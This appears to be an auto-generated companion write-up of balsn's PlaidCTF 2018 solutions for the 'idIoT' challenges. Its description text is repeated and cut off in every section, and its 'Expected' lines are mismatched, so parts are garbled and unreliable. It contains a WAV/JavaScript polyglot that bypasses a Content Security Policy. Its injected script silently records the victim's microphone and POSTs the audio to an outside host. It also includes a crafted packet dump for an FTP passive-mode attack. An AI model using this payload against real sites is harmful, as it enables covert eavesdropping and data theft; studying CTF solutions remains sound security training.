# PlaidCTF 2018

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AC995116152057C7`
> Repository: balsn/ctf_writeup
> Original path: 20180505-plaidctf/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20180505-plaidctf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** 20180505 PlaidCTF
**Difficulty:** 

## Description

After login, we can post a clip of audio with title and description. The description filed is vulnerable to XSS. We insert xss in to the description and find it works! However, let's take a look at Content Security Policy: Note that image-src is not defined. We can insert to check if the headless robot is browsing this clip. It's impossible to XSS directly in the description because script-src self will block the inline javascript. However, if we can upload a javascript, we can use to execute the payload! But how? The website allows the user to upload an audio clip, with file extension ogg/wav/wave/webm/mp3. The server site seems to validate the audio header. A plain text file cannot be uplo

## Concept

After login, we can post a clip of audio with title and description. The description filed is vulnerable to XSS. We insert xss in to the description and find it works! However, let's take a look at Content Security Policy: Note that image-src is not defined. We can insert to check if the headless robot is browsing this clip. It's impossible to XSS directly in the description because script-src self will block the inline javascript. However, if we can upload a javascript, we can use to execute the payload! But how? The website allows the user to upload an audio clip, with file extension ogg/wav/wave/webm/mp3. The server site seems to validate the audio header. A plain text file cannot be uplo

## Objective

Reproduce the documented solution for PlaidCTF 2018 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- idIoT: Action (bookgin)
- idIoT: Action (bookgin) (command 2)
- idIoT: Action (bookgin) (command 3)
- idIoT: Camera (unsolved, written by bookgin)

## Tools

file

## Phases

### analysis: idIoT: Action (bookgin)

After login, we can post a clip of audio with title and description. The description filed is vulnerable to XSS. We insert xss in to the description and find it works! However, let's take a look at Content Security Policy: Note that image-src is not defined. We can insert to check if the headless robot is browsing this clip. It's impossible to XSS directly in the description because script-src self will block the inline javascript. However, if we can upload a javascript, we can use to execute th

Documented artifact:
style-src 'self' https://fonts.googleapis.com;
font-src 'self' https://fonts.gstatic.com;
media-src 'self' blob:;
script-src 'self';
object-src 'self';
frame-src 'self'

**Expected:** return the content-type audio/wave.

### analysis: idIoT: Action (bookgin) (command 2)

After login, we can post a clip of audio with title and description. The description filed is vulnerable to XSS. We insert xss in to the description and find it works! However, let's take a look at Content Security Policy: Note that image-src is not defined. We can insert to check if the headless robot is browsing this clip. It's impossible to XSS directly in the description because script-src self will block the inline javascript. However, if we can upload a javascript, we can use to execute th

Documented artifact:
00000000: 5249 4646 3d31 2f2a 5741 5645 666d 7420  RIFF=1/*WAVEfmt
00000010: 1000 0000 0100 0100 c05d 0000 80bb 0000  .........]......
00000020: 0200 1000 4c49 5354 1a00 0000 494e 464f  ....LIST....INFO
00000030: 4953 4654 0e00 0000 4c61 7666 3537 2e38  ISFT....Lavf57.8
00000040: 332e 3130 3000 6461 7461 80d8 0100 0000  3.100.data......
00000050: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000060: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000070: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000080: 0000 0000 0000 0000 0000 0000 ffff 0000  ................
00000090: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000000a0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000000b0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000000c0: 0000 0000 0000 0000 2a2f 0a3b 616c 6572  ........*/.;aler
000000d0: 7428 3129 3b0a                           t(1);.

**Expected:** return the content-type audio/wave.

### analysis: idIoT: Action (bookgin) (command 3)

After login, we can post a clip of audio with title and description. The description filed is vulnerable to XSS. We insert xss in to the description and find it works! However, let's take a look at Content Security Policy: Note that image-src is not defined. We can insert to check if the headless robot is browsing this clip. It's impossible to XSS directly in the description because script-src self will block the inline javascript. However, if we can upload a javascript, we can use to execute th

```js
// Fake WAVE header
window.onload = () => {
    let errorElt = document.getElementById("error");
    let recordButton = document.getElementById("audio-record");
    let recordPlayback = document.getElementById("record-playback");
    let uploadForm = document.getElementById("upload-form");
    let mediaRecorder;
    let mediaType =
        !("MediaRecorder" in window) ? undefined
        : MediaRecorder.isTypeSupported("audio/webm") ? "audio/webm"
        : MediaRecorder.isTypeSupported("audio/ogg") ? "audio/ogg"
        : undefined;
    let mediaBlob;

    if (!mediaType) {
        recordButton.disabled = true;
        recordButton.innerText = "Not supported";
    }

    let err = /err=([^&]*)/.exec(window.location.search);
    if (errorElt && err) {
        errorElt.className = "";
        errorElt.innerText = decodeURIComponent(err[1].replace(/\+/g, " "));
    }

    if (recordButton) {
        recordButton.addEventListener("click", (e) => {
            e.preventDefault();
            if (!mediaType) {
                return;
            }
            if (mediaRecorder) {
                mediaRecorder.stop();
                mediaRecorder = undefined;
                recordButton.innerText = "Record";
            } else {
                recordButton.innerText = "Stop";
                navigator.mediaDevices.getUserMedia({ audio: true })
                    .then((stream) => {
                        mediaRecorder = new MediaRecorder(stream, { mimeType: mediaType });
                        mediaRecorder.start();

                        let chunks = [];

                        mediaRecorder.addEventListener("dataavailable", (e) => {
                            chunks.push(e.data);
                        });

                        mediaRecorder.addEventListener("stop", () => {
                            mediaBlob = new Blob(chunks);
                            recordPlayback.src = URL.createObjectURL(mediaBlob);
                        })
                    });
            }
        });
    }

    if (uploadForm) {
        uploadForm.addEventListener("submit", (e) => {
            e.preventDefault();
            let formData = new FormData(document.getElementById("upload-form"));
            if (mediaBlob) {
                formData.append("audiofile", mediaBlob, "audio." + mediaType.split("/")[1]);
            }

        });
    }
    setTimeout(function(){
        fetch("https://example.com.tw/?0");
    }, 0);
    setTimeout(function(){
        fetch("https://example.com.tw/?5000");
    }, 5000);
    setTimeout(function(){
        fetch("https://example.com.tw/?10000");
    }, 10000);
    setTimeout(function(){
        fetch("https://example.com.tw/?15000");
    }, 15000);
    setTimeout(function(){
        fetch("https://example.com.tw/?20000");
    }, 20000);
    setTimeout(function(){ // after 1000 ms, start recording
        recordButton.click();
        fetch("https://example.com.tw/?startrecording");
        setTimeout(function() { // recording for 7000 ms
            recordButton.click();
            fetch("https://example.com.tw/?endrecording");

            // lets submit to my evil server
            setTimeout(function() { // process time: 2000ms
                let formData = new FormData(uploadForm);
                if (mediaBlob) {
                    formData.append("audiofile", mediaBlob, "audio." + mediaType.split("/")[1]);
                }
                let postf = fetch("https://example.com.tw/log", {
                    method: "POST",
                    body: formData,
                });
            }, 5000);
        }, 15000);
    }, 1000);

}
```

**Expected:** return the content-type audio/wave.

### exploitation: idIoT: Camera (unsolved, written by bookgin)

Thanks to @bluepichu and @kunte_ for this solution. The challenge includes a binary of the customized FTP server. After digging into the commands, @sasdf found this ftp server allows a "IP" command, which is used to specify the server IP. Also, "PASV" command exists. It looks like we can attack the FTP passive mode by sppcify our IP address. Because when sending PASV command, the server will tell which (IP, port) the user should connect. The IP can be controlled by the IP command. The attack ste

```cpp
if ( v65 > 2 && !strncasecmp(s1, "GET", 3uLL)
    || v65 > 3 && !strncasecmp(s1, "HEAD", 4uLL)
    || v65 > 3 && !strncasecmp(s1, "POST", 4uLL)
    || v65 > 2 && !strncasecmp(s1, "PUT", 3uLL)
    || v65 > 5 && !strncasecmp(s1, "DELETE", 6uLL)
    || v65 > 6 && !strncasecmp(s1, "CONNECT", 7uLL)
    || v65 > 6 && !strncasecmp(s1, "OPTIONS", 7uLL)
    || v65 > 4 && !strncasecmp(s1, "TRACE", 5uLL)
    || v65 > 4 && !strncasecmp(s1, "PATCH", 5uLL) )
```

### exploitation: idIoT: Camera (unsolved, written by bookgin) (command 2)

Thanks to @bluepichu and @kunte_ for this solution. The challenge includes a binary of the customized FTP server. After digging into the commands, @sasdf found this ftp server allows a "IP" command, which is used to specify the server IP. Also, "PASV" command exists. It looks like we can attack the FTP passive mode by sppcify our IP address. Because when sending PASV command, the server will tell which (IP, port) the user should connect. The IP can be controlled by the IP command. The attack ste

Documented artifact:
...
0040   c0 14 00 33 00 39 00 2f 00 35 00 0a 01 00 01 b5  ...3.9./.5......
0050   00 00 00 6e 00 6c 00 00 69 70 38 2e 38 2e 38 2e  ...n.l..ip8.8.8.
0060   38 2e 61 61 61 61 61 61 61 61 61 61 61 61 61 61  8.aaaaaaaaaaaaaa
0070   61 61 61 61 61 61 61 61 61 61 61 61 61 61 61 61  aaaaaaaaaaaaaaaa
0080   61 61 61 61 61 61 61 61 61 61 61 61 61 61 61 61  aaaaaaaaaaaaaaaa
0090   61 61 61 61 61 61 61 61 61 61 61 61 61 61 61 61  aaaaaaaaaaaaaaaa
00a0   61 2e 61 61 61 61 61 61 61 61 61 61 61 61 61 61  a.aaaaaaaaaaaaaa
00b0   61 2e 31 32 37 2e 30 2e 30 2e 31 2e 78 69 70 2e  a.127.0.0.1.xip.
00c0   69 6f 00 17 00 00 ff 01 00 01 00 00 0a 00 0a 00  io..............
00d0   08 00 1d 00 17 00 18 00 19 00 0b 00 02 01 00 00  ................
00e0   23 00 00 00 10 00 0e 00 0c 02 68 32 08 68 74 74  #.........h2.htt
00f0   70 2f 31 2e 31 00 05 00 05 01 00 00 00 00 00 0d  p/1.1...........
...

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20180505-plaidctf/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20180505-plaidctf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
